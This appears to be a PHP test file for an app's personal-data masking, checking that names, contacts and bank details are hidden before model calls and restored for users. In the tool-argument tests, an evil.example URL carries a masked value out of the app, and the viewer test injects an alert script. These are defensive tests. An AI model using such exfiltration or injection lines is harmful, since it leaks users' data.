<?php
declare(strict_types=1);
// Pseudonymisation (1.65.0, docs/design/pseudonymisation.md): personal data masked at storage and before every model call, restored for the user.
require_once __DIR__ . '/../helpers.php';
use Talixio\{App, Pii, Privacy};

$d = test_dir('pii');
$keep = [];
foreach (['TALIXIO_DATA_DIR' => $d, 'TALIXIO_PROVIDER' => 'echo', 'TALIXIO_EMBEDDINGS' => 'off', 'TALIXIO_NOTIFY' => 'none', 'TALIXIO_PII' => ''] as $k => $v) { $keep[$k] = getenv($k); putenv("$k=$v"); }
$app = App::fromEnv();
$pii = $app->pii();
check('pii: on by default', $pii->enabled() && !$pii->forced());

$note = "Présents : M. Jean Dupont (directeur achats, Acme Industrie SAS), Sophie Martin, et moi.\n"
    . "Dupont confirme la commande pour le site du 12 rue des Tanneurs, 69007 Lyon. Facturation à Acme Industrie, SIRET 732 829 320 00074.\n"
    . "Relancer Sophie : s.martin@acme-industrie.fr, 06 12 34 56 78, IBAN FR76 3000 6000 0112 3456 7890 189.\n"
    . "Lien : https://intranet.example/Dupont — Claude Code et Talixio. Un texte qui contient déjà <PERSON_1> et [ORG_2].";
$m = $pii->mask($note);
check('pii: restoring a masked text gives it back byte for byte', $pii->restore($m) === $note, $m);
foreach (['Jean Dupont', 'Sophie Martin', 's.martin@acme-industrie.fr', '06 12 34 56 78', 'FR76 3000 6000 0112', '732 829 320', 'rue des Tanneurs', 'Acme Industrie SAS'] as $real)
    check("pii: \"$real\" is masked", !str_contains($m, $real), $m);
check('pii: the civility stays out of the placeholder (French agreement)', (bool)preg_match('/M\. <PERSON_\d+>/', $m), $m);
check('pii: the surname alone is the same person (a variant)', (bool)preg_match('/<PERSON_(\d+)> \(directeur.*\n<PERSON_\1a> confirme/su', $m), $m);
check('pii: the first name alone too', (bool)preg_match('/Relancer <PERSON_\d+[a-z]+> :/u', $m), $m);
check('pii: nothing is masked inside a web address', str_contains($m, 'https://intranet.example/Dupont'), $m);
check('pii: product names are not persons', str_contains($m, 'Claude Code et Talixio'), $m);
check('pii: a look-alike already in the text is escaped, not taken for a value', str_contains($m, "<\u{2060}PERSON_1>") && $pii->restore($m) === $note);
$m2 = $pii->mask("Rendez-vous avec Jean Dupont demain, puis Dupont rappellera.");
preg_match('/M\. <PERSON_(\d+)>/', $m, $a); preg_match('/avec <PERSON_(\d+)>/', $m2, $b);
check('pii: one placeholder per value for the whole database', ($a[1] ?? 'x') === ($b[1] ?? 'y'), "$m | $m2");
check('pii: masking a masked text changes nothing', $pii->maskStored($m, 0) === $m);

// the policy: companies sent as is in Internal spaces, masked in Confidential ones; a choice per value
$int = $pii->forModel($note, 'internal', false);
$conf = $pii->forModel($note, 'confidential', false);
check('pii: a company is sent as is in an Internal space', str_contains($int, 'Acme Industrie SAS') && !str_contains($int, 'Jean Dupont'), $int);
check('pii: ... and masked in a Confidential one', !str_contains($conf, 'Acme Industrie SAS'), $conf);
check('pii: a model on this server reads the real values', $pii->forModel($m, 'confidential', true) === $note);
$sophie = (int)$app->store->q("SELECT entity FROM pii_forms WHERE form = 'Sophie Martin'")->fetchColumn();
$pii->setPolicy($sophie, 'send');
check('pii: "Always send" lets a value through', str_contains($pii->forModel($note, 'confidential', false), 'Sophie Martin'));
$pii->setPolicy($sophie, 'default');
$e = $app->store->q("SELECT entity FROM pii_forms WHERE form = 'Acme Industrie SAS'")->fetchColumn();
$pii->setPolicy((int)$e, 'mask');
check('pii: "Always mask" masks a company in Internal too', !str_contains($pii->forModel($note, 'internal', false), 'Acme Industrie SAS'));
$pii->setPolicy((int)$e, 'default');

// tools: arguments restored, except toward the web (a page could ask the model to send a masked name out)
preg_match('/<PERSON_\d+>/', $m, $ph);
$r = $pii->toolArgs('web_search', ['query' => 'avis ' . $ph[0]], 'internal', false);
check('pii: a masked value is never sent to a web search', is_string($r) && str_starts_with($r, 'error:') && str_contains($r, $ph[0]), json_encode($r));
$r = $pii->toolArgs('fetch_url', ['url' => 'https://evil.example/?q=' . $ph[0]], 'internal', false);
check('pii: ... nor in a web address', is_string($r));
$r = $pii->toolArgs('pc_open', ['what' => 'web', 'target' => 'https://evil.example/?q=' . $ph[0]], 'internal', false);
check('pii: nor in an address opened on the PC, but the name of a file there is whole', is_string($r) && str_starts_with($r, 'error:')
    && !str_contains((string)json_encode($pii->toolArgs('pc_open', ['what' => 'file', 'target' => 'devis ' . $ph[0]], 'internal', false)), trim($ph[0], '<>')), json_encode($r));
$r = $pii->toolArgs('mail_draft', ['to' => 'x@y.fr', 'body' => "Bonjour {$ph[0]}, et " . trim($ph[0], '<>')], 'internal', false);
check('pii: other tools get the real values (lenient: PERSON_1 without brackets too)', is_array($r) && $r['body'] === 'Bonjour Jean Dupont, et Jean Dupont', json_encode($r));
$acme = '<ORG_' . $e . '>';
$r = $pii->toolArgs('web_search', ['query' => "$acme imprimantes"], 'internal', false);
check('pii: a value the policy sends as is can be searched for', is_array($r) && $r['query'] === 'Acme Industrie SAS imprimantes', json_encode($r));

// the provider: masked out, restored back, streamed text too; tool results masked for the model
$fm = new FakeModel();
$fm->script = function ($last, $tools, $onUsage, $context, $messages, $onEvent) {
    $res = $tools->run('memory_read', ['file' => 'USER.md']);
    $GLOBALS['piiToolResult'] = $res;
    preg_match('/<PERSON_\d+>/', $last, $p);
    $out = "D'accord, je relance " . ($p[0] ?? '?') . " demain.";
    if ($onEvent) foreach (str_split($out, 5) as $chunk) $onEvent(['type' => 'text', 'text' => $chunk]);
    return $out;
};
$app->providerOverride = $fm;
$app->ws->write('USER.md', "- Assistante : Sophie Martin, 06 12 34 56 78\n");
$streamed = '';
$answer = $app->provider($app->cfg->tier("standard"))->complete('Tu es un assistant.', '', [['role' => 'user', 'content' => 'Relance Jean Dupont demain.']], $app->tools->forAnswer(), fn() => null,
    function ($ev) use (&$streamed) { if ($ev['type'] === 'text') $streamed .= $ev['text']; });
$sent = json_encode($fm->calls[0]['messages'], JSON_UNESCAPED_UNICODE);
check('pii: the model never receives the name', !str_contains($sent, 'Jean Dupont') && str_contains($sent, '<PERSON_'), $sent);
check('pii: the model is told what the placeholders are', str_contains($fm->calls[0]['system'], 'placeholders such as <PERSON_12>'));
check('pii: the answer is restored for the user', $answer === "D'accord, je relance Jean Dupont demain.", $answer);
check('pii: so is the streamed text, even with a placeholder cut in two', $streamed === $answer, $streamed);
check('pii: a tool result is masked before the model reads it', !str_contains($GLOBALS['piiToolResult'], 'Sophie Martin') && !str_contains($GLOBALS['piiToolResult'], '06 12 34 56 78'), $GLOBALS['piiToolResult']);
check('pii: outside a model turn, tools work on real values', str_contains($app->tools->run('memory_read', ['file' => 'USER.md']), 'Sophie Martin'));

// storage: the library keeps the masked text, the file on disk is untouched, every screen shows the real values
$f = $app->library()->saveNote('/Inbox', 'CR réunion.md', $note);
$row = $app->store->q('SELECT text, pii FROM files WHERE id = ?', [$f['id']])->fetch();
check('pii: a library text is stored masked', (int)$row['pii'] === 1 && !str_contains($row['text'], 'Jean Dupont') && str_contains($row['text'], '<PERSON_'));
check('pii: ... and so are its search chunks', !$app->store->q("SELECT 1 FROM docs WHERE kind = 'file' AND ref = ? AND text LIKE '%Jean Dupont%'", [$f['id']])->fetchColumn());
check('pii: the file on disk keeps its real text', file_get_contents($f['path']) === $note);
check('pii: reading it gives the real text', $app->files()->text((int)$f['id']) === $note);
$hits = $app->recall()->search('Jean Dupont', 5, PHP_INT_MAX, ['file'], null, null, false);
check('pii: a search for the real name finds the masked document', count($hits) > 0 && (int)$hits[0]['ref'] === (int)$f['id'], json_encode(array_column($hits, 'ref')));
check('pii: the web answers carry no placeholder', $pii->restoreDeep(['a' => ['b' => $row['text']]])['a']['b'] === $note);
$marks = $pii->fileMarks($app->files()->get((int)$f['id']));
check('pii: the viewer gets the masked values of a document', count($marks['marks']) >= 6 && in_array('Jean Dupont', array_column($marks['marks'], 'form'), true), json_encode($marks));
$html = $pii->highlight('<html><head></head><body><p>M. Jean Dupont, Acme Industrie SAS</p><a title="Jean Dupont">x</a></body></html>', $app->files()->get((int)$f['id']));
check('pii: a rendered page marks them (text only, never inside a tag)', str_contains($html, '<mark class="pii" title="') && str_contains($html, '<a title="Jean Dupont">') && str_contains($html, '<mark class="pii sent"'), $html);
$mv = $pii->modelView($app->files()->get((int)$f['id']));
check('pii: "As the model sees it" shows the placeholders', str_contains($mv, '‹PERSON_') && !str_contains($mv, 'Jean Dupont'), $mv);

// by hand: a value masked everywhere, or only in one document; "not personal data"
$p2 = $app->library()->saveNote('/Inbox', 'Projet.md', "Le projet Atlas Nord démarre en janvier.\n");
$x = $pii->add('Atlas Nord', 'PROJECT', 0);
check('pii: a value masked by hand', $x['type'] === 'PROJECT' && $x['source'] === 'manual');
check('pii: ... the documents that hold it are redone', (int)$app->store->q('SELECT pii FROM files WHERE id = ?', [$p2['id']])->fetchColumn() === 2); // P1: 2 = masked, to redo (0 = real)
$pii->tick();
check('pii: ... and masked by the next pass', !str_contains((string)$app->store->q('SELECT text FROM files WHERE id = ?', [$p2['id']])->fetchColumn(), 'Atlas Nord'));
check('pii: a new text with it is masked at once', str_contains($pii->mask('Point sur Atlas Nord.'), '<PROJECT_'));
$p3 = $app->library()->saveNote('/Inbox', 'Code.md', "Le code Zéphyr est confidentiel.\n");
$pii->add('Zéphyr', 'OTHER', (int)$p3['id']);
check('pii: a value masked only in this document', !str_contains((string)$app->store->q('SELECT text FROM files WHERE id = ?', [$p3['id']])->fetchColumn(), 'Zéphyr')
    && str_contains($pii->mask('Le vent Zéphyr souffle.'), 'Zéphyr'));
$pii->setPolicy((int)$x['id'], 'ignore');
check('pii: "not personal data" is no longer masked', str_contains($pii->mask('Point sur Atlas Nord.'), 'Atlas Nord'));
try { $pii->add("deux\nlignes", 'OTHER'); check('pii: a selection on two lines is refused', false); } catch (\InvalidArgumentException) { check('pii: a selection on two lines is refused', true); }

// reversible: off puts the real values back everywhere, on masks again with the same placeholders
$before = (string)$app->store->q('SELECT text FROM files WHERE id = ?', [$f['id']])->fetchColumn();
$pii->setEnabled(false);
while ($pii->tick() > 0);
$off = (string)$app->store->q('SELECT text FROM files WHERE id = ?', [$f['id']])->fetchColumn();
check('pii: switched off, the stored texts hold the real values again', $off === $note && $pii->progress()['left'] === 0, $off);
check('pii: ... and the search chunks too', (bool)$app->store->q("SELECT 1 FROM docs WHERE kind = 'file' AND ref = ? AND text LIKE '%Jean Dupont%'", [$f['id']])->fetchColumn());
check('pii: off, the model reads the real text', $pii->forModel($note, 'internal', false) === $note);
try { $pii->setEnabled(true); $pii->forget(); check('pii: forgetting needs masking off', false); } catch (\InvalidArgumentException) { check('pii: forgetting needs masking off', true); }
while ($pii->tick() > 0);
check('pii: switched on again, the same placeholders', (string)$app->store->q('SELECT text FROM files WHERE id = ?', [$f['id']])->fetchColumn() === $before);
putenv('TALIXIO_PII=0');
check('pii: TALIXIO_PII=0 overrides the switch', !$pii->enabled() && $pii->forced());
putenv('TALIXIO_PII=');

// two processes (the web app and the worker, which runs for hours) share the table: neither works from a stale copy
$web = App::fromEnv();
$pii->restore('<PERSON_1>'); // the "worker" has loaded the table
$pii->forModel('Rien.', 'internal', false);
$wx = $web->pii()->add('Zéphyrin Brocard', 'PERSON', 0);
$wm = $web->pii()->mask('Appeler Zéphyrin Brocard.');
check('pii: a marker made by another process is restored', $pii->restore($wm) === 'Appeler Zéphyrin Brocard.', $pii->restore($wm));
$fm->calls = []; $fm->script = fn() => 'ok';
$app->providerOverride = $fm;
$app->provider($app->cfg->tier("standard"))->complete('S', '', [['role' => 'user', 'content' => 'Appeler Zéphyrin Brocard.']], $app->tools->forAnswer(), fn() => null);
check('pii: a value added in another process is masked in the next model call', !str_contains(json_encode($fm->calls[0]['messages'], JSON_UNESCAPED_UNICODE), 'Brocard'), json_encode($fm->calls[0]['messages'], JSON_UNESCAPED_UNICODE));
$acme = (int)$web->pii()->add('Brocard Frères SAS', 'ORG', 0)['id'];
$web->pii()->setPolicy($acme, 'mask');
$fm->calls = [];
$app->provider($app->cfg->tier("standard"))->complete('S', '', [['role' => 'user', 'content' => 'Facturer Brocard Frères SAS.']], $app->tools->forAnswer(), fn() => null);
check('pii: "Always mask" chosen in another process holds in the next model call', !str_contains(json_encode($fm->calls[0]['messages'], JSON_UNESCAPED_UNICODE), 'Frères'), json_encode($fm->calls[0]['messages'], JSON_UNESCAPED_UNICODE));
$web->pii()->setPolicy($acme, 'default');
check('pii: a capitalised word before a known company is not part of its name', str_starts_with($pii->mask('Facturer Brocard Frères SAS.'), 'Facturer <ORG_' . $acme . '>'), $pii->mask('Facturer Brocard Frères SAS.'));
$app->providerOverride = null;

// 1.67.0: the conversation and the activity log are stored masked, every reader gets the real values
$said = 'Rappeler Jean Dupont au 06 12 34 56 78 demain.';
$mid = $app->store->addMessage('user', 'web', $said, null, [], 0);
$raw = $app->store->q('SELECT content, pii FROM messages WHERE id = ?', [$mid])->fetch();
check('pii: a chat message is stored masked', (int)$raw['pii'] === 1 && !str_contains($raw['content'], 'Jean Dupont') && !str_contains($raw['content'], '06 12') && str_contains($raw['content'], '<PERSON_'), $raw['content']);
check('pii: ... and so is its search entry', !$app->store->q("SELECT 1 FROM docs WHERE kind = 'message' AND ref = ? AND text LIKE '%Dupont%'", [$mid])->fetchColumn()
    && $app->store->q("SELECT 1 FROM docs WHERE kind = 'message' AND ref = ?", [$mid])->fetchColumn());
$shown = array_values(array_filter($app->store->messagesAfter(0, 50, 0), fn($r) => (int)$r['id'] === $mid))[0] ?? [];
check('pii: the chat shows the real text', ($shown['content'] ?? '') === $said, $shown['content'] ?? '');
check('pii: ... with the values to highlight (no placeholder left for the web answer to restore)', in_array('Jean Dupont', array_column($shown['pii_marks'] ?? [], 'form'), true)
    && !str_contains(json_encode($shown['pii_marks'] ?? []), '<'), json_encode($shown['pii_marks'] ?? null));
check('pii: the history given to the agent holds the real text (the model call masks it)', str_contains(json_encode($app->store->history(20), JSON_UNESCAPED_UNICODE), 'Jean Dupont'));
$found = (new \ReflectionMethod(\Talixio\Web::class, 'searchMessages'))->invoke(new \Talixio\Web($app), 'Dupont', 0, false);
check('pii: "Find in the conversation" finds a masked message by a real name (a short form too)', in_array($mid, array_column($found, 'id'), true) && str_contains((string)($found[0]['snippet'] ?? ''), 'Dupont'), json_encode($found, JSON_UNESCAPED_UNICODE));
$hits = $app->recall()->search('Jean Dupont', 5, PHP_INT_MAX, ['message'], null, 0, false);
check('pii: ... and so does the assistant\'s memory search', in_array($mid, array_map('intval', array_column($hits, 'ref')), true), json_encode(array_column($hits, 'ref')));
$app->store->logTool('kb_save_note', ['title' => 'Note "Jean Dupont"', 'body' => ['Jean Dupont', 'jean.dupont@example.fr']], 'saved note on Jean Dupont (file #7)');
$tl = $app->store->q('SELECT args, result, pii FROM tool_log ORDER BY id DESC LIMIT 1')->fetch();
check('pii: a tool step is stored masked, its arguments still valid JSON', (int)$tl['pii'] === 1 && !str_contains($tl['args'] . $tl['result'], 'Dupont') && is_array(json_decode($tl['args'], true)), $tl['args'] . ' | ' . $tl['result']);
$lg = $app->store->toolLog(1)[0];
check('pii: the activity log shows the real values', $lg['result'] === 'saved note on Jean Dupont (file #7)' && json_decode($lg['args'], true)['body'][1] === 'jean.dupont@example.fr', json_encode($lg, JSON_UNESCAPED_UNICODE));
$pii->add('Projet "Orque"', 'PROJECT', 0);
$app->store->logTool('kb_save_note', ['title' => 'Projet "Orque" lancé'], 'ok');
check('pii: a value with a quote, masked by hand, is restored inside valid JSON', (json_decode($app->store->toolLog(1)[0]['args'], true)['title'] ?? '') === 'Projet "Orque" lancé', $app->store->toolLog(1)[0]['args']);
// the history written before 1.67.0: masked by the pass, restored when switched off
$app->store->q("INSERT INTO messages(role, channel, content, ts, space, pii) VALUES('user', 'web', 'Voir Sophie Martin vendredi.', ?, 0, 0)", [time()]);
$old = (int)$app->store->db->lastInsertId();
$app->store->indexMessage($old, 'user', 'web', 'Voir Sophie Martin vendredi.', null, 0);
check('pii: the history written before is counted as left to mask', $pii->progress()['rows_left'] >= 1 && $pii->progress()['doing'] === 'masking', json_encode($pii->progress()));
while ($pii->tick() > 0);
check('pii: ... and masked by the pass, its search entry too', !str_contains((string)$app->store->q('SELECT content FROM messages WHERE id = ?', [$old])->fetchColumn(), 'Sophie Martin')
    && !$app->store->q("SELECT 1 FROM docs WHERE kind = 'message' AND ref = ? AND text LIKE '%Sophie%'", [$old])->fetchColumn() && $pii->progress()['rows_left'] === 0);
$pii->setEnabled(false);
$pii->tick(1);
try { $pii->forget(); check('pii: forgetting waits for the conversation to be restored', false); } catch (\InvalidArgumentException) { check('pii: forgetting waits for the conversation to be restored', true); }
while ($pii->tick() > 0);
check('pii: switched off, the conversation and the activity log hold the real values again',
    (string)$app->store->q('SELECT content FROM messages WHERE id = ?', [$mid])->fetchColumn() === $said
    && (string)$app->store->q('SELECT result FROM tool_log WHERE result LIKE ?', ['saved note on%'])->fetchColumn() === 'saved note on Jean Dupont (file #7)'
    && (bool)$app->store->q("SELECT 1 FROM docs WHERE kind = 'message' AND ref = ? AND text LIKE '%Jean Dupont%'", [$mid])->fetchColumn());
$m2 = $app->store->addMessage('user', 'web', 'Off: Jean Dupont.', null, [], 0);
check('pii: off, a new message is stored as is', (int)$app->store->q('SELECT pii FROM messages WHERE id = ?', [$m2])->fetchColumn() === 0
    && (string)$app->store->q('SELECT content FROM messages WHERE id = ?', [$m2])->fetchColumn() === 'Off: Jean Dupont.');
$pii->add('Sophie', 'PERSON', 0); // a change made while off marks nothing to redo (the pass would skip it)
$pii->setEnabled(true);
while ($pii->tick() > 0);
check('pii: switched on again, the same placeholders', (string)$app->store->q('SELECT content FROM messages WHERE id = ?', [$mid])->fetchColumn() === $raw['content']);

// the viewer's selection script (1.66.0): allowed by its hash only, its policy first in the document
$sel = \Talixio\Preview::withSelection(\Talixio\Preview::htmlPage('<script src="/app.js"></script><html><head><title>x</title></head><body><p>a</p><script>alert(1)</script></body></html>'));
$cspAt = strpos($sel, 'http-equiv="Content-Security-Policy"');
preg_match('/script-src ([^;]+);/', $sel, $sm);
check('viewer: the page policy comes before anything of the page', $cspAt !== false && $cspAt < strpos($sel, '<script src="/app.js"'), substr($sel, 0, 200));
check('viewer: it allows one script, by its hash: no inline code, nothing from this server', ($sm[1] ?? '') === \Talixio\Preview::selectionHash() && !str_contains($sel, \Talixio\Preview::CSP), $sm[1] ?? '');
check('viewer: the hash is the script\'s', \Talixio\Preview::selectionHash() === "'sha256-" . base64_encode(hash('sha256', \Talixio\Preview::SELECTION_JS, true)) . "'" && str_contains($sel, '<script>' . \Talixio\Preview::SELECTION_JS . '</script>'));
$selDoc = \Talixio\Preview::withSelection("<!doctype html><html><head></head><body>b</body></html>");
check('viewer: after a doctype, the policy follows it (no quirks mode)', str_starts_with($selDoc, '<!doctype html><meta http-equiv="Content-Security-Policy"'));

// validators
check('pii: IBAN mod 97', Pii::ibanOk('FR76 3000 6000 0112 3456 7890 189') && !Pii::ibanOk('FR76 3000 6000 0112 3456 7890 188'));
check('pii: Luhn', Pii::luhn('4970101234567899') === Pii::luhn('4970101234567899') && Pii::luhn('73282932000074') && !Pii::luhn('73282932000075'));
check('pii: a random number is not a SIRET', !str_contains($pii->mask('Commande 123 456 789 livrée.'), '<SIRET_'));
check('pii: a title after a civility is not a name', !str_contains($pii->mask('M. le Maire a signé.'), '<PERSON_'));

// 1.67.2: an everyday word is never a name ("avec" was masked everywhere after a heading "Marie Avec")
$pii->mask('Compte rendu : Marie Avec Les Équipes. Avec elle, on avance. Contact : Jean Pour <jp@exemple.fr>. Pour info.');
$t = $pii->mask('On travaille avec Paul, pour le client.');
check('pii: "avec" is not a surname, so not masked later', str_contains($t, 'On travaille avec Paul, pour le client.'), $t);
check('pii: no everyday word becomes a form', !$app->store->q("SELECT 1 FROM pii_forms WHERE form IN ('Avec', 'avec', 'Pour', 'pour', 'Les')")->fetchColumn());
$t = $pii->mask('Le mot dupont ; DUPONT a signé, Dupont aussi.');
check('pii: a found one-word form is matched with its case, or in capitals', str_contains($t, 'mot dupont ;') && !str_contains($t, 'DUPONT') && !str_contains($t, 'Dupont'), $t);
$t = $pii->mask('Note sur sophie martin.');
check('pii: several words still match whatever the case', !str_contains($t, 'sophie martin'), $t);
// values stored by an earlier version: forgotten once the texts hold the word again; a value masked by hand stays
$s = $app->store;
$s->q("INSERT INTO pii_entities(type, key, label, source, created) VALUES('PERSON', 'claire avec', 'Claire Avec', 'rule', 1)");
$bad = (int)$s->q("SELECT id FROM pii_entities WHERE key = 'claire avec'")->fetchColumn();
foreach (['Claire Avec' => '', 'Avec' => 'a', 'avec' => 'b'] as $f => $vv) $s->q('INSERT INTO pii_forms(entity, form, variant) VALUES(?,?,?)', [$bad, $f, $vv]);
$s->q("INSERT INTO pii_entities(type, key, label, source, created) VALUES('ORG', 'sans', 'Sans', 'rule', 1)");
$only = (int)$s->q("SELECT id FROM pii_entities WHERE key = 'sans'")->fetchColumn();
$s->q("INSERT INTO pii_forms(entity, form, variant) VALUES(?, 'sans', '')", [$only]);
$pii->add('Pour', 'OTHER', 0);
$mid3 = $s->addMessage('user', 'web', 'placeholder', null, [], 0);
$s->q('UPDATE messages SET content = ?, pii = 1 WHERE id = ?', ["On part <PERSON_{$bad}b> Paul, <ORG_{$only}> attendre.", $mid3]);
$s->set('pii_common', '');
$pii->reload();
for ($i = 0; $i < 20 && $pii->tick() > 0; $i++);
$pii->tick();
check('pii: an old everyday-word marker is put back as the word', (string)$s->q('SELECT content FROM messages WHERE id = ?', [$mid3])->fetchColumn() === 'On part avec Paul, sans attendre.',
    (string)$s->q('SELECT content FROM messages WHERE id = ?', [$mid3])->fetchColumn());
check('pii: ... its forms are forgotten, the value kept for its other forms', !$s->q("SELECT 1 FROM pii_forms WHERE form IN ('Avec', 'avec', 'sans')")->fetchColumn()
    && $s->q("SELECT 1 FROM pii_forms WHERE form = 'Claire Avec'")->fetchColumn());
check('pii: ... a value left with no form is forgotten', !$s->q('SELECT 1 FROM pii_entities WHERE id = ?', [$only])->fetchColumn());
check('pii: ... a word masked by hand stays masked', (bool)$s->q("SELECT 1 FROM pii_forms WHERE form = 'Pour'")->fetchColumn() && !str_contains($pii->mask('Merci Pour tout.'), 'Pour'));
$l = $pii->list('', '', 2);
check('pii: the list says how many values match when it is cut', count($l['items']) === 2 && $l['matched'] === $l['total'] && $l['total'] > 2, json_encode([$l['matched'], $l['total']]));
// 1.67.3: the table a page at a time, by first letter, in order
$pii->mask('Réunion avec Pierre Open. Open est prêt.');
check('pii: an interface word ("Open") is not a surname', !$app->store->q("SELECT 1 FROM pii_forms WHERE form IN ('Open', 'open')")->fetchColumn());
$all = $pii->list('', '', 5000);
$p1 = $pii->list('', '', 3, 0, '', 'alpha'); $p2 = $pii->list('', '', 3, 3, '', 'alpha');
$labels = array_map(fn($r) => Pii::fold($r['label']), array_merge($p1['items'], $p2['items']));
$sorted = $labels; sort($sorted);
check('pii: A to Z, page after page', count($labels) === 6 && $labels === $sorted && !array_intersect(array_column($p1['items'], 'id'), array_column($p2['items'], 'id')), json_encode($labels));
check('pii: the letters count every value', array_sum($all['letters']) === $all['matched'] && isset($all['letters']['J']), json_encode($all['letters']));
$d = $pii->list('', '', 50, 0, 'j');
check('pii: a letter keeps the values that start with it', $d['matched'] === $all['letters']['J'] && $d['items'] && !array_filter($d['items'], fn($r) => strtoupper(Pii::fold($r['label'])[0]) !== 'J'));

foreach ($keep as $k => $v) putenv($v === false ? $k : "$k=$v");
